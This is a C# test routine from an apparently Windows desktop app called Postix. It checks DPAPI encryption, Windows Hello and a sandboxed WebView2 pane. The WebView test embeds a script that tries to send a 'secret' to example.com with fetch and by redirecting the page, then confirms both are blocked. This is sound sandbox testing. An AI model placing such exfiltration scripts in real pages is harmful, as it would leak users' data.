using Avalonia;
using Avalonia.Controls;
using Avalonia.Threading;
using Postix.Core;

namespace Postix.UI;

/// `Postix --native-check`: the parts that exist only on real Windows, run by the build on GitHub with the very file
/// that is shipped. Trimming .NET must not break them, and no other check can see it if it does.
static class NativeCheck
{
    static int failures;
    static void Check(bool ok, string what)
    {
        Console.WriteLine((ok ? "ok: " : "FAILED: ") + what);
        if (!ok) failures++;
    }

    public static int Run(AppBuilder app)
    {
        if (!OperatingSystem.IsWindows()) { Console.WriteLine("native-check: Windows only"); return 0; }
        var box = new DpapiBox();
        var secret = "secret \u2713"u8.ToArray();
        var sealed_ = box.Protect(secret);
        Check(!sealed_.AsSpan().SequenceEqual(secret) && box.Unprotect(sealed_)?.AsSpan().SequenceEqual(secret) == true, "DPAPI encrypts and opens again");

        app.SetupWithoutStarting();
        var stop = new CancellationTokenSource();
        Dispatcher.UIThread.Post(async () =>
        {
            try { await Hello(); await Visualizer(); }
            catch (Exception e) { Check(false, "native check: " + e); }
            stop.Cancel();
        });
        _ = Task.Delay(TimeSpan.FromSeconds(60)).ContinueWith(_ => stop.Cancel());
        Dispatcher.UIThread.MainLoop(stop.Token);
        Check(done, "native check finished in time");
        Console.WriteLine(failures == 0 ? "native-check: OK" : $"native-check: {failures} failed");
        Console.Out.Flush();
        return failures == 0 ? 0 : 1;
    }

    static bool done;

    static async Task Hello()
    {
        if (!OperatingSystem.IsWindowsVersionAtLeast(10, 0, 17763)) return;
        var state = await Windows.Security.Credentials.UI.UserConsentVerifier.CheckAvailabilityAsync();
        Check(true, "Windows Hello answers: " + state);
    }

    static async Task Visualizer()
    {
        Check(VisualizerPane.WebViewAvailable, "WebView2 is installed here");
        if (!VisualizerPane.WebViewAvailable) return;
        NetworkMode.IsOnline = false;
        var opened = new List<string>();
        VisualizerPane.Open = opened.Add;
        var pane = new VisualizerPane(new Visualization
        {
            Html = "<html><head></head><body><table id=t><tr><td>1</td><td>2</td></tr></table>"
                 + "<script>window.sent='waiting';fetch('https://example.com/?d=secret').then(()=>window.sent='sent').catch(()=>window.sent='blocked');</script></body></html>",
        });
        var host = pane.Children.OfType<WebView2Host>().First();
        var w = new Window { Content = pane, Width = 500, Height = 300, ShowActivated = false, ShowInTaskbar = false };
        w.Show();
        string? cells = null, sent = null;
        for (var i = 0; i < 200 && host.StartError == null && (cells != "2" || sent is null or "\"waiting\"" or "null"); i++)
        {
            await Task.Delay(100);
            cells = await host.Eval("document.querySelectorAll('#t td').length");
            sent = await host.Eval("window.sent");
        }
        Check(cells == "2", $"WebView2 shows the page (cells {cells}, {host.StartError ?? "no error"})");
        Check(sent == "\"blocked\"", $"Offline page can't send anything out ({sent})");
        await host.Eval("location.href='https://example.com/?d=secret'");
        await Task.Delay(500);
        Check(await host.Eval("document.querySelectorAll('#t td').length") == "2" && opened.Count == 0, "a script can't move the page or open the browser");
        w.Close();
        done = true;
    }
}
